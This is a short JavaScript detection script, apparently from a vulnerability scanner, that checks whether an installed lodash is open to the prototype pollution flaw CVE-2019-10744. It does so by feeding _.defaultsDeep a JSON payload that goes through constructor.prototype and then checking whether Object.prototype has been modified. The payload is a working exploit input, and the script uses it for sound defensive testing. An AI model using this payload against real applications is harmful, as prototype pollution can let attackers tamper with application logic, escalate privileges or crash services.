// Prototype pollution in _.defaultsDeep (CVE-2019-10744): the __proto__ route
// had been closed before, constructor.prototype was still open.
// whichver: package = npm:lodash
// whichver: advisory = GHSA-jf85-cpcp-j695

var _ = require('lodash');

if (!_.defaultsDeep) {
  console.log('whichver: absent no defaultsDeep');
} else {
  _.defaultsDeep({}, JSON.parse('{"constructor": {"prototype": {"polluted": "yes"}}}'));
  console.log(({}).polluted ? 'whichver: affected Object.prototype was changed' : 'whichver: unaffected');
}
